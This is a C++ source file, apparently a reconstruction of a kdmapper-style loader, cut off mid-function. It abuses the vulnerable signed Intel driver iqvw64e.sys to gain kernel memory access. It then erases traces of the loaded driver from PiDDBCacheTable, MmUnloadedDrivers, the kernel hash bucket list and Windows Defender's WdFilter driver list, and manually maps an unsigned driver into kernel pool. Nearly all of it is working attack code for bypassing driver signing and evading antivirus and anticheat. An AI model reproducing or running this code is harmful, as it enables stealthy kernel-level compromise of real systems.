        buffer = VirtualAlloc(nullptr, buffer_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE); // @0x14000d87b
        status = ZwQuerySystemInformation(
            static_cast<SYSTEM_INFORMATION_CLASS>(nt::SystemExtendedHandleInformation),
            buffer, buffer_size, &buffer_size);                       // @0x14000d8a0
    }
    if (status < 0 || buffer == nullptr) {                            // @0x14000d8ad / @0x14000d8b5
        if (buffer) VirtualFree(buffer, 0, MEM_RELEASE);              // @0x14000e24d
        return false;
    }

    // @0x14000d8be..@0x14000d904: locate the `\\.\Nal` handle of this process
    uint64_t object = 0;
    auto* handle_info = static_cast<nt::PSYSTEM_HANDLE_INFORMATION_EX>(buffer);
    for (ULONG_PTR i = 0; i < handle_info->HandleCount; ++i) {
        const nt::SYSTEM_HANDLE& handle = handle_info->Handles[i];
        if (handle.UniqueProcessId != reinterpret_cast<HANDLE>(static_cast<uint64_t>(GetCurrentProcessId()))) {
            continue;                                                 // @0x14000d8f0
        }
        if (handle.HandleValue == g_IntelDeviceHandle) {              // @0x14000d8f2
            object = reinterpret_cast<uint64_t>(handle.Object);       // @0x14000d8d6
            break;
        }
    }
    VirtualFree(buffer, 0, MEM_RELEASE);                              // @0x14000d914
    if (!object) return false;                                        // @0x14000d91d

    uint64_t device_object = 0;
    if (!intel_nal_copy_memory(&device_object, reinterpret_cast<void*>(object + 0x8), sizeof(device_object)) ||
        !device_object) {                                             // @0x14000d935..@0x14000d949
        MessageBoxA(nullptr, "Failed to find device_object", "Driver", MB_ICONERROR); // @0x14000e107
        return false;
    }

    uint64_t driver_object = 0;
    if (!intel_nal_copy_memory(&driver_object, reinterpret_cast<void*>(device_object + 0x8), sizeof(driver_object)) ||
        !driver_object) {                                             // @0x14000d961..@0x14000d975
        MessageBoxA(nullptr, "Failed to find driver_object", "Driver", MB_ICONERROR); // @0x14000dfd2
        return false;
    }

    uint64_t driver_section = 0;
    if (!intel_nal_copy_memory(&driver_section, reinterpret_cast<void*>(driver_object + 0x28), sizeof(driver_section)) ||
        !driver_section) {                                            // @0x14000d98d..@0x14000d9a1
        MessageBoxA(nullptr, "Failed to find driver_section", "Driver", MB_ICONERROR); // @0x14000de9d
        return false;
    }

    UNICODE_STRING driver_name{};
    if (!intel_nal_copy_memory(&driver_name, reinterpret_cast<void*>(driver_section + 0x58), sizeof(driver_name)) ||
        driver_name.Length == 0) {                                    // @0x14000d9bc..@0x14000d9d0
        MessageBoxA(nullptr, "Failed to find driver name", "Driver", MB_ICONERROR); // @0x14000dd51
        return false;
    }

    // @0x14000d9d6..@0x14000da07: new wchar_t[Length / 2 + 1], zero-initialised
    const size_t name_chars = static_cast<size_t>(driver_name.Length) / 2ULL + 1ULL;
    auto name = std::make_unique<wchar_t[]>(name_chars);
    if (!intel_nal_copy_memory(name.get(), driver_name.Buffer, driver_name.Length)) { // @0x14000da18 /* original: sub_14000cad0 */
        MessageBoxA(nullptr, "Failed to read driver name", "Driver", MB_ICONERROR); // @0x14000da25
        return false;                                                 // @0x14000dd2f (delete[] via unique_ptr)
    }

    // @0x14000db5e..@0x14000db7c: MiRememberUnloadedDriver checks Length > 0
    driver_name.Length = 0;
    if (!intel_nal_copy_memory(reinterpret_cast<void*>(driver_section + 0x58), &driver_name, sizeof(driver_name))) { // original: sub_14000cad0
        MessageBoxA(nullptr, "Failed to write driver name length", "Driver", MB_ICONERROR); // @0x14000db82
        return false;                                                 // @0x14000dd2f
    }

    return true;                                                      // @0x14000dd3f
}

// @0x14000b550..0x14000c45f: Clears the mapped driver from `WdFilter.sys`
// RuntimeDriversList / RuntimeDriversCount / RuntimeDriversArray (upstream:
// intel_driver::ClearWdFilterDriverList).  The byte patterns and masks are the
// upstream ones; their raw bytes live at @0x140044aa8/@0x140044a98 (list),
// @0x140044ad0/@0x140044ac0 (count), @0x140044af8/@0x140044ae0 (MpFreeDriverInfoEx
// v1) and @0x140044b28/@0x140044b10 (v2).  Every MessageBox string below was
// decoded from the xorstr argument at the annotated VA.
bool clear_wdfilter_driver_list() { // original: sub_14000b550
    const uint64_t wd_filter = get_kernel_module_address("WdFilter.sys");         // @0x14000b5e0..@0x14000b61e
    if (!wd_filter) {                                                 // @0x14000b62a
        return true;                                                  // @0x14000b62f (not loaded, clear skipped)
    }

    // List anchor: mov rcx,[rip+disp32]; inc dword ptr [rip+disp32...] (tail)
    static constexpr uint8_t kRuntimeDriversList[] = {                // @0x140044aa8
        0x48, 0x8B, 0x0D, 0x00, 0x00, 0x00, 0x00, 0xFF, 0x05,
    };
    static constexpr char kRuntimeDriversListMask[] = "xxx????xx";    // @0x140044a98

    // Count anchor: inc dword ptr [rip+disp32]; cmp [rcx],rdx
    static constexpr uint8_t kRuntimeDriversCount[] = {               // @0x140044ad0
        0xFF, 0x05, 0x00, 0x00, 0x00, 0x00, 0x48, 0x39, 0x11,
    };
    static constexpr char kRuntimeDriversCountMask[] = "xx????xxx";   // @0x140044ac0

    // MpFreeDriverInfoEx epilogue tail (v1): store, call rel32, jmp rel32
    static constexpr uint8_t kMpFreeDriverInfoEx1[] = {               // @0x140044af8
        0x89, 0x00, 0x08, 0xE8, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xE9,
    };
    static constexpr char kMpFreeDriverInfoExMask1[] = "x?xx???????????x"; // @0x140044ae0

    // MpFreeDriverInfoEx epilogue tail (v2, extra alignment bytes):
    // store, call rel32, jmp rel32
    static constexpr uint8_t kMpFreeDriverInfoEx2[] = {               // @0x140044b28
        0x89, 0x00, 0x08, 0x00, 0x00, 0x00, 0xE8, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xE9,
    };
    static constexpr char kMpFreeDriverInfoExMask2[] = "x?x???x???????????x"; // @0x140044b10

    uint64_t runtime_drivers_list = find_pattern_in_section(
        "PAGE", wd_filter, kRuntimeDriversList, kRuntimeDriversListMask); // @0x14000b64d..@0x14000b666
    if (!runtime_drivers_list) {                                      // @0x14000b6a4
        MessageBoxA(nullptr, "Failed to find WdFilter RuntimeDriversList", "Driver", MB_ICONERROR); // @0x14000b803
        return false;
    }

    const uint64_t runtime_drivers_count_ref = find_pattern_in_section(
        "PAGE", wd_filter, kRuntimeDriversCount, kRuntimeDriversCountMask); // @0x14000b856..@0x14000b86f
    if (!runtime_drivers_count_ref) {                                 // @0x14000b875
        MessageBoxA(nullptr, "Failed to find WdFilter RuntimeDriversCount", "Driver", MB_ICONERROR); // @0x14000b803
        return false;
    }

    uint64_t mp_free_driver_info_ex_ref = find_pattern_in_section(
        "PAGE", wd_filter, kMpFreeDriverInfoEx1, kMpFreeDriverInfoExMask1); // @0x14000ba28..@0x14000ba41
    if (!mp_free_driver_info_ex_ref) {                                // @0x14000ba47
        mp_free_driver_info_ex_ref = find_pattern_in_section(
            "PAGE", wd_filter, kMpFreeDriverInfoEx2, kMpFreeDriverInfoExMask2); // @0x14000ba5f..@0x14000ba78
        if (!mp_free_driver_info_ex_ref) {                            // @0x14000ba83
            MessageBoxA(nullptr, "Failed to find WdFilter MpFreeDriverInfoEx", "Driver", MB_ICONERROR); // @0x14000b803
            return false;
        }
        mp_free_driver_info_ex_ref += 3;                              // @0x14000bc1f
    }

    // @0x14000bc23..@0x14000bcb4: the compiler inlined ResolveRelativeAddress and the
    // `RuntimeDriversList - 8` list-head adjustment (ptr + 7 + rel - 8 = ptr + rel - 1).
    int32_t relative = 0;
    if (intel_nal_copy_memory(&relative, reinterpret_cast<void*>(runtime_drivers_list + 3), sizeof(relative))) { // original: sub_14000cad0
        runtime_drivers_list = static_cast<uint64_t>(static_cast<int64_t>(runtime_drivers_list) +
                                                     static_cast<int64_t>(relative) - 1);
    } else {
        runtime_drivers_list = static_cast<uint64_t>(-8);             // @0x14000bc3e
    }

    // @0x14000bc51..@0x14000bcb4: RuntimeDriversCount = ptr + 6 + rel,
    // RuntimeDriversArray = count + 8, count+1 = the "empty" marker written later.
    uint64_t runtime_drivers_count = 0;
    uint64_t runtime_drivers_array = 8;
    uint64_t runtime_drivers_count_plus_one = 1;
    relative = 0;
    if (intel_nal_copy_memory(&relative, reinterpret_cast<void*>(runtime_drivers_count_ref + 2), sizeof(relative))) { // original: sub_14000cad0
        runtime_drivers_count = static_cast<uint64_t>(static_cast<int64_t>(runtime_drivers_count_ref) +
                                                      static_cast<int64_t>(relative) + 6);
        runtime_drivers_array = static_cast<uint64_t>(static_cast<int64_t>(runtime_drivers_count_ref) +
                                                      static_cast<int64_t>(relative) + 0xE);
        runtime_drivers_count_plus_one = static_cast<uint64_t>(static_cast<int64_t>(runtime_drivers_count_ref) +
                                                               static_cast<int64_t>(relative) + 7);
    }
    intel_nal_copy_memory(&runtime_drivers_array, reinterpret_cast<void*>(runtime_drivers_array),
                  sizeof(runtime_drivers_array));                     // @0x14000bcaf

    uint64_t mp_free_driver_info_ex = 0;
    relative = 0;
    if (intel_nal_copy_memory(&relative, reinterpret_cast<void*>(mp_free_driver_info_ex_ref + 4), sizeof(relative))) { // original: sub_14000cad0
        mp_free_driver_info_ex = static_cast<uint64_t>(static_cast<int64_t>(mp_free_driver_info_ex_ref) +
                                                       static_cast<int64_t>(relative) + 8); // @0x14000bcd4..@0x14000bcdc
    }

    // @0x14000bcf1..@0x14000bdda: walk the RuntimeDriversList entries
    uint64_t entry = 0;
    if (!intel_nal_copy_memory(&entry, reinterpret_cast<void*>(runtime_drivers_list), sizeof(entry))) { // original: sub_14000cad0
        entry = 0;                                                    // @0x14000bcf7
    }
    while (entry != runtime_drivers_list) {
        UNICODE_STRING image_name{};
        if (intel_nal_copy_memory(&image_name, reinterpret_cast<void*>(entry + 0x10), sizeof(image_name))) { // @0x14000bd1e /* original: sub_14000cad0 */
            // @0x14000bd2b..@0x14000bd57: new wchar_t[Length / 2 + 1], zero-initialised
            auto name = std::make_unique<wchar_t[]>(static_cast<ULONG64>(image_name.Length) / 2ULL + 1ULL);
            if (intel_nal_copy_memory(name.get(), image_name.Buffer, image_name.Length)) { // @0x14000bd6d /* original: sub_14000cad0 */
                const std::wstring driver_name = generate_random_driver_name();      // @0x14000bd7d
                if (wcsstr(name.get(), driver_name.c_str()) != nullptr) { // @0x14000bd92
                    // @0x14000bde5..@0x14000c43c: remove from RuntimeDriversArray + unlink
                    const uint64_t same_index_list = entry - 0x10;
                    bool removed = false;
                    for (int k = 0; k < 0x100; ++k) {                  // max RuntimeDriversArray elements
                        uint64_t value = 0;
                        intel_nal_copy_memory(&value, reinterpret_cast<void*>(runtime_drivers_array + k * 8),
                                      sizeof(value));                  // @0x14000be1c
                        if (value != same_index_list) continue;

                        intel_nal_copy_memory(reinterpret_cast<void*>(runtime_drivers_array + k * 8),
                                      &runtime_drivers_count_plus_one,
                                      sizeof(runtime_drivers_count_plus_one)); // @0x14000c020
                        uint64_t next = 0;
                        if (!intel_nal_copy_memory(&next, reinterpret_cast<void*>(entry), sizeof(next))) next = 0; // @0x14000c032
                        uint64_t prev = 0;
                        if (!intel_nal_copy_memory(&prev, reinterpret_cast<void*>(entry + 8), sizeof(prev))) prev = 0; // @0x14000c058
                        intel_nal_copy_memory(reinterpret_cast<void*>(next + 8), &prev, sizeof(prev)); // @0x14000c082
                        intel_nal_copy_memory(reinterpret_cast<void*>(prev), &next, sizeof(next));     // @0x14000c098

                        uint32_t count = 0;
                        intel_nal_copy_memory(&count, reinterpret_cast<void*>(runtime_drivers_count), sizeof(count)); // @0x14000c0b1
                        --count;
                        intel_nal_copy_memory(reinterpret_cast<void*>(runtime_drivers_count), &count, sizeof(count)); // @0x14000c0c6

                        // @0x14000c0d4..@0x14000c0f6: DriverInfo magic check
                        uint16_t magic = 0;
                        intel_nal_copy_memory(&magic, reinterpret_cast<void*>(entry - 0x20), sizeof(magic));
                        if (magic == 0xDA18) {
                            call_kernel_function_via_nt_add_atom<void>(nullptr, mp_free_driver_info_ex, entry - 0x20); // @0x14000c446
                        } else {
                            MessageBoxA(nullptr,
                                "DriverInfo Magic is invalid, new wdfilter version?, driver info will not be released to prevent bsod",
                                "Driver", MB_ICONERROR);             // @0x14000c437
                        }
                        removed = true;
                        break;
                    }
                    if (!removed) {
                        MessageBoxA(nullptr, "Failed to remove from RuntimeDriversArray", "Driver", MB_ICONERROR); // @0x14000bff8
                    }
                    return removed;                                   // @0x14000c455
                }
            }
        }
        if (!intel_nal_copy_memory(&entry, reinterpret_cast<void*>(entry), sizeof(entry))) { // @0x14000bdc8 /* original: sub_14000cad0 */
            entry = 0;                                                // @0x14000bdd3
        }
    }
    return false;                                                     // @0x14000b81a
}

// @0x140009d60..0x14000b54f: Orchestrates BYOVD Intel driver load, cleanup of all 4 kernel traces, and handle acquisition
int32_t intel_byovd_load_session() {
    // @0x140009d90..0x140009da3: srand(GetCurrentThreadId() * (uint32_t)_time64(nullptr))
    srand(static_cast<unsigned int>(GetCurrentThreadId() * static_cast<uint32_t>(_time64(nullptr))));

    // @0x140009da9..0x140009dd2: Check if `\\.\Nal` is already open in system
    HANDLE hNalExisting = CreateFileW(L"\\\\.\\Nal", 0, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hNalExisting != INVALID_HANDLE_VALUE) { // @0x140009dd7..0x140009ddf
        CloseHandle(hNalExisting);              // @0x140009de9
        MessageBoxA(nullptr, "Driver already in use", "Driver", MB_ICONERROR); // @0x140009f32
        return static_cast<int32_t>(0xC0000718u); // @0x140009f37
    }

    // @0x140009f41..0x14000a0b8: Drop embedded `iqvw64e.sys` (34,568 B @0x14003b720) to `%TEMP%\<rand>`
    const std::wstring drv_path = build_temp_driver_path();
    if (drv_path.empty()) {
        MessageBoxA(nullptr, "Can't find TEMP folder", "Driver", MB_ICONERROR); // @0x14000a09a
        return static_cast<int32_t>(0xC0000001u);
    }
    _wremove(drv_path.c_str());                // @0x14000a0b8
    if (g_EmbeddedIntelDriverSize == 0) {
        // OpenPotassium: the proprietary signed iqvw64e.sys is not shipped in
        // the open-source tree. Build with
        //   -DPOTASSIUM_IQVW64E_PATH=<path-to-iqvw64e.sys>
        // to embed it and restore the original @0x14000a0e6 write path.
        MessageBoxA(nullptr, "iqvw64e.sys was not embedded at build time (set POTASSIUM_IQVW64E_PATH)",
                    "Driver", MB_ICONERROR);
        return static_cast<int32_t>(0xC0000001u);
    }
    {
        std::ofstream out(drv_path, std::ios::binary);
        out.write(reinterpret_cast<const char*>(g_EmbeddedIntelDriver), static_cast<std::streamsize>(g_EmbeddedIntelDriverSize)); // original: 0x8708 = 34568 @0x14000a0e6
        if (out.fail()) {
            MessageBoxA(nullptr, "Failed to create driver file", "Driver", MB_ICONERROR); // @0x14000a2d8
            return static_cast<int32_t>(0xC000016Au); // @0x14000a2dd
        }
    }

    // @0x14000a3ce..0x14000a6d1: SE_DEBUG_PRIVILEGE (20 = 0x14)
    BOOLEAN dbg_prev = FALSE;
    if (RtlAdjustPrivilege(20, TRUE, FALSE, &dbg_prev) < 0) {
        MessageBoxA(nullptr, "Failed to acquire SeDebugPrivilege", "Driver", MB_ICONERROR); // @0x14000a8e0? / @0x14000a55f
        _wremove(drv_path.c_str());
        return static_cast<int32_t>(0xC0000001u);
    }

    // @0x14000a6d6..0x14000a8f9: Register & ZwLoadDriver
    const std::wstring svc_name = generate_random_driver_name();
    if (register_and_load_service_driver(drv_path, svc_name) < 0) { // original: sub_1400169b0
        MessageBoxA(nullptr, "Failed to register and start service for the driver", "Driver", MB_ICONERROR); // @0x14000a8e0
        _wremove(drv_path.c_str());
        return static_cast<int32_t>(0xC0000001u);
    }

    // @0x14000a8fe..0x14000a98c: Open `\\.\Nal` (`0xC0000000`, `0x80`)
    g_IntelDeviceHandle = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (g_IntelDeviceHandle == INVALID_HANDLE_VALUE) {
        MessageBoxA(nullptr, "Failed to load driver iqvw64e.sys", "Driver", MB_ICONERROR); // @0x14000b512
        intel_byovd_unload_and_wipe();
        return static_cast<int32_t>(0xC0000225u); // @0x14000b51d
    }

    // @0x14000a9a0..0x14000ab10: Resolve `ntoskrnl.exe`
    g_NtOsKrnlBase = get_kernel_module_address("ntoskrnl.exe");
    if (!g_NtOsKrnlBase) {
        MessageBoxA(nullptr, "Failed to get ntoskrnl.exe", "Driver", MB_ICONERROR); // @0x14000ab00
        intel_byovd_unload_and_wipe();
        return static_cast<int32_t>(0xC0000251u); // @0x14000ab0b
    }

    // @0x14000ab15..0x14000ab48: Verify MZ signature at `g_NtOsKrnlBase` via Intel read
    IMAGE_DOS_HEADER kern_dos{};
    if (!intel_nal_copy_memory(&kern_dos, reinterpret_cast<void*>(g_NtOsKrnlBase), sizeof(kern_dos)) || kern_dos.e_magic != IMAGE_DOS_SIGNATURE) { // original: sub_14000cad0
        MessageBoxA(nullptr, "Can't exploit intel driver, is there any antivirus or anticheat running?\n", "Driver", MB_ICONERROR); // @0x14000b38b
        intel_byovd_unload_and_wipe();
        return static_cast<int32_t>(0xC000007Bu); // @0x14000b396
    }

    // @0x14000ab4e..0x14000afa6: Clear PiDDBCacheTable, g_KernelHashBucketList, MmUnloadedDrivers, WdFilterDriverList
    if (!clear_piddb_cache_table()) { // original: sub_14000f1c0
        MessageBoxA(nullptr, "Failed to ClearPiDDBCacheTable", "Driver", MB_ICONERROR); // @0x14000ac6c
        intel_byovd_unload_and_wipe();
        return static_cast<int32_t>(0xC0001056u); // @0x14000ac77
    }
    if (!clear_kernel_hash_bucket_list()) { // original: sub_1400109c0
        MessageBoxA(nullptr, "Failed to ClearKernelHashBucketList", "Driver", MB_ICONERROR); // @0x14000ae01
        intel_byovd_unload_and_wipe();
        return static_cast<int32_t>(0xC0002056u); // @0x14000ae0b
    }
    if (!clear_mm_unloaded_drivers()) { // original: sub_14000d810
        MessageBoxA(nullptr, "Failed to ClearMmUnloadedDrivers", "Driver", MB_ICONERROR); // @0x14000af8a
        intel_byovd_unload_and_wipe();
        return static_cast<int32_t>(0xC0003056u); // @0x14000af95
    }
    if (!clear_wdfilter_driver_list()) { // original: sub_14000b550
        MessageBoxA(nullptr, "Failed to ClearWdFilterDriverList", "Driver", MB_ICONERROR); // @0x14000b11e
        intel_byovd_unload_and_wipe();
        return static_cast<int32_t>(0xC0004056u); // @0x14000b129
    }
    return 0;
}

// Bounds helpers for the manually mapped PE image.  Every offset read from the
// untrusted/embedded image must satisfy offset <= image_size - length.
static bool image_range_ok(const uint8_t* image, size_t image_size, uint64_t offset, uint64_t length) {
    return image != nullptr && offset <= image_size && length <= image_size - offset;
}

static bool image_cstring_ok(const uint8_t* image, size_t image_size, uint64_t offset) {
    if (!image || offset >= image_size) return false;
    return std::memchr(image + offset, 0, image_size - static_cast<size_t>(offset)) != nullptr;
}

// @0x140014300..0x140014549: Fixes `/GS` security cookie (`0x2B992DDFA232`) inside mapped kernel driver
static bool fix_mapped_security_cookie(uint8_t* local_img, size_t image_size, uint64_t remote_base) {
    if (!image_range_ok(local_img, image_size, 0, sizeof(IMAGE_DOS_HEADER))) return false;
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(local_img);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    if (dos->e_lfanew < 0 || !image_range_ok(local_img, image_size,
                                              static_cast<uint64_t>(dos->e_lfanew),
                                              sizeof(IMAGE_NT_HEADERS64))) {
        return false;
    }
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(local_img + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    const auto& lc_dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG]; // +0xD8 @0x14001433c
    if (!lc_dir.VirtualAddress) return true;
    if (!image_range_ok(local_img, image_size, lc_dir.VirtualAddress,
                        sizeof(IMAGE_LOAD_CONFIG_DIRECTORY64))) {
        return false;
    }
    auto* lc = reinterpret_cast<IMAGE_LOAD_CONFIG_DIRECTORY64*>(local_img + lc_dir.VirtualAddress);
    if (!lc->SecurityCookie) return true;

    const uint64_t cookie_value = lc->SecurityCookie;
    const uint64_t preferred_base = nt->OptionalHeader.ImageBase;
    uint64_t cookie_rva = 0;
    if (cookie_value >= remote_base && cookie_value - remote_base < image_size) {
        cookie_rva = cookie_value - remote_base;
    } else if (cookie_value >= preferred_base && cookie_value - preferred_base < image_size) {
        cookie_rva = cookie_value - preferred_base;
    } else {
        return false;
    }
    if (!image_range_ok(local_img, image_size, cookie_rva, sizeof(uint64_t))) return false;

    uint64_t* cookie_ptr = reinterpret_cast<uint64_t*>(local_img + cookie_rva);
    if (*cookie_ptr != 0x2B992DDFA232ULL) {    // @0x14001435c
        MessageBoxA(nullptr, "StackCookie already fixed!? this shouldn't happen!", "Driver", MB_ICONERROR); // @0x1400144fa
        return false;
    }
    uint64_t new_cookie = (static_cast<uint64_t>(GetCurrentProcessId()) ^ GetCurrentThreadId() ^ 0x2B992DDFA232ULL); // @0x14001451b..@0x14001452a
    if (new_cookie == 0x2B992DDFA232ULL) new_cookie = 0x2B992DDFA233ULL; // @0x14001452d
    *cookie_ptr = new_cookie;
    return true;
}

// @0x140014550..0x14001461e: Resolves imports in local mapped image against kernel modules
static bool resolve_mapped_driver_imports(uint8_t* local_img, size_t image_size) {
    if (!image_range_ok(local_img, image_size, 0, sizeof(IMAGE_DOS_HEADER))) return false;
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(local_img);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    if (dos->e_lfanew < 0 || !image_range_ok(local_img, image_size,
                                              static_cast<uint64_t>(dos->e_lfanew),
                                              sizeof(IMAGE_NT_HEADERS64))) {
        return false;
    }
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(local_img + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    const auto& imp_dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!imp_dir.VirtualAddress) return true;
    if (!image_range_ok(local_img, image_size, imp_dir.VirtualAddress,
                        sizeof(IMAGE_IMPORT_DESCRIPTOR))) {
        return false;
    }

    uint64_t imp_off = imp_dir.VirtualAddress;
    while (image_range_ok(local_img, image_size, imp_off, sizeof(IMAGE_IMPORT_DESCRIPTOR))) {
        auto* imp = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(local_img + imp_off);
        if (imp->Name == 0 && imp->FirstThunk == 0) break;
        if (!image_cstring_ok(local_img, image_size, imp->Name)) return false;
        const char* mod_name = reinterpret_cast<const char*>(local_img + imp->Name);
        const uint64_t kbase = get_kernel_module_address(mod_name); // @0x140014583
        if (!kbase) return false;

        const uint64_t thunk_rva = imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk;
        const uint64_t iat_rva = imp->FirstThunk;
        if (!image_range_ok(local_img, image_size, thunk_rva, sizeof(uint64_t)) ||
            !image_range_ok(local_img, image_size, iat_rva, sizeof(uint64_t))) {
            return false;
        }
        auto* oft = reinterpret_cast<uint64_t*>(local_img + thunk_rva);
        auto* ft = reinterpret_cast<uint64_t*>(local_img + iat_rva);
        bool thunk_terminated = false;
        while (image_range_ok(local_img, image_size,
                              static_cast<uint64_t>(reinterpret_cast<uint8_t*>(oft) - local_img),
                              sizeof(uint64_t)) &&
               image_range_ok(local_img, image_size,
                              static_cast<uint64_t>(reinterpret_cast<uint8_t*>(ft) - local_img),
                              sizeof(uint64_t))) {
            const uint64_t thunk = *oft;
            if (thunk == 0) {
                thunk_terminated = true;
                break;
            }
            if ((thunk & IMAGE_ORDINAL_FLAG64) != 0) return false;
            if (!image_range_ok(local_img, image_size, thunk, sizeof(IMAGE_IMPORT_BY_NAME))) {
                return false;
            }
            auto* ibn = reinterpret_cast<IMAGE_IMPORT_BY_NAME*>(local_img + thunk);
            const uint64_t name_rva = thunk + offsetof(IMAGE_IMPORT_BY_NAME, Name);
            if (!image_cstring_ok(local_img, image_size, name_rva)) return false;
            uint64_t fn = get_kernel_module_export(kbase, reinterpret_cast<const char*>(ibn->Name)); // @0x1400145a6
            if (!fn && kbase != g_NtOsKrnlBase) {
                fn = get_kernel_module_export(g_NtOsKrnlBase, reinterpret_cast<const char*>(ibn->Name)); // @0x1400145c5 fallback to ntoskrnl.exe
            }
            if (!fn) return false;
            *ft = fn;
            ++oft;
            ++ft;
        }
        if (!thunk_terminated) return false;
        imp_off += sizeof(IMAGE_IMPORT_DESCRIPTOR);
    }
    return true;
}

// @0x140014620..0x14001568b: Manual-maps raw PE (`potassium_driver.sys` @0x14004f1e0) into kernel pool via `iqvw64e.sys`
// ABI from the only caller @0x140019840: rcx/rdx/r8/r9, then
// [rsp+0x20]=destroy_header, [rsp+0x28..0x38]=reserved, [rsp+0x40]=out_status.
uint64_t kdmapper_map_driver(
    const uint8_t* raw_pe,
    size_t raw_size,
    size_t /*zero2*/,
    bool free_mode,
    bool destroy_header,
    uint64_t /*reserved6*/,
    uint64_t /*reserved7*/,
    uint64_t /*reserved8*/,
    uint32_t* out_status
) {
    if (out_status) *out_status = 0;
    if (!raw_pe || raw_size < sizeof(IMAGE_DOS_HEADER)) {
        MessageBoxA(nullptr, "Invalid format of PE image", "Driver", MB_ICONERROR); // @0x1400147e6
        return 0;
    }
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(raw_pe);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew < 0 ||
        static_cast<uint64_t>(dos->e_lfanew) > raw_size ||
        sizeof(IMAGE_NT_HEADERS64) > raw_size - static_cast<uint64_t>(dos->e_lfanew)) { // @0x140014664
        MessageBoxA(nullptr, "Invalid format of PE image", "Driver", MB_ICONERROR); // @0x1400147e6
        return 0;
    }
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(raw_pe + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { // 0x20B @0x1400147f2
        MessageBoxA(nullptr, "Invalid format of PE image", "Driver", MB_ICONERROR);
        return 0;
    }

    const uint64_t section_table_end =
        static_cast<uint64_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) +
        static_cast<uint64_t>(nt->FileHeader.NumberOfSections) * sizeof(IMAGE_SECTION_HEADER);
    if (section_table_end > raw_size) {
        MessageBoxA(nullptr, "Invalid section table in PE image", "Driver", MB_ICONERROR);
        return 0;
    }

    const uint32_t img_size = nt->OptionalHeader.SizeOfImage;          // @0x140014935
    const uint32_t hdr_size = nt->OptionalHeader.SizeOfHeaders;
    if (img_size == 0 || hdr_size == 0 || hdr_size > img_size || hdr_size > raw_size ||
        nt->OptionalHeader.AddressOfEntryPoint == 0 ||
        nt->OptionalHeader.AddressOfEntryPoint >= img_size) {
        MessageBoxA(nullptr, "Invalid PE image dimensions", "Driver", MB_ICONERROR);
        return 0;
    }

    uint8_t* local_img = static_cast<uint8_t*>(VirtualAlloc(
        nullptr, img_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)); // @0x140014948
    if (!local_img) return 0;

    uint64_t k_pool = 0;
    auto cleanup_fail = [&](const char* message) -> uint64_t {
        if (message && message[0]) {
            MessageBoxA(nullptr, message, "Driver", MB_ICONERROR);
        }
        if (k_pool) {
            (void)kernel_ex_free_pool(k_pool);
            k_pool = 0;
        }
        VirtualFree(local_img, 0, MEM_RELEASE);
        if (out_status) *out_status = 0;
        return 0;
    };

    // @0x140014966..0x140014980: always allocate and copy the full image.  The
    // old destroy_header path allocated `img_size - SizeOfHeaders` and then copied
    // `img_size` bytes into it, overwriting the adjacent non-paged pool header.
    // With destroy_header requested we zero the header region in the local copy
    // after all PE-driven fixups, so the remote pool layout stays at ImageBase.
    k_pool = kernel_ex_allocate_executable_pool(img_size, 0x706D4B50u /* PKMp */);
    if (!k_pool) {
        return cleanup_fail("Failed to allocate executable remote image in kernel"); // @0x140014b49
    }

    // @0x140014b67..0x140014bc1: Copy headers and sections (`IMAGE_FIRST_SECTION`)
    std::memcpy(local_img, raw_pe, hdr_size);
    const auto* sec = IMAGE_FIRST_SECTION(nt);
    for (uint16_t i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++sec) {
        if ((sec->Characteristics & IMAGE_SCN_CNT_UNINITIALIZED_DATA) == 0 && sec->SizeOfRawData != 0) { // @0x140014b97
            const uint64_t src_off = sec->PointerToRawData;
            const uint64_t raw_len = sec->SizeOfRawData;
            const uint64_t dst_off = sec->VirtualAddress;
            if (dst_off > img_size || raw_len > img_size - dst_off ||
                src_off > raw_size || raw_len > raw_size - src_off) {
                return cleanup_fail("Invalid section bounds in PE image");
            }
            std::memcpy(local_img + dst_off, raw_pe + src_off, static_cast<size_t>(raw_len));
        }
    }

    // @0x140014be4..0x140014bef: Apply base relocations (`k_pool - ImageBase`)
    const int64_t reloc_delta = static_cast<int64_t>(k_pool) - static_cast<int64_t>(nt->OptionalHeader.ImageBase);
    const auto& rd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (reloc_delta != 0 && rd.Size != 0) {
        if (rd.VirtualAddress > img_size || rd.Size > img_size - rd.VirtualAddress) {
            return cleanup_fail("Invalid relocation directory in PE image");
        }
        uint64_t cursor = rd.VirtualAddress;
        const uint64_t end = cursor + rd.Size;
        while (cursor + sizeof(IMAGE_BASE_RELOCATION) <= end) {
            const auto* blk = reinterpret_cast<const IMAGE_BASE_RELOCATION*>(local_img + cursor);
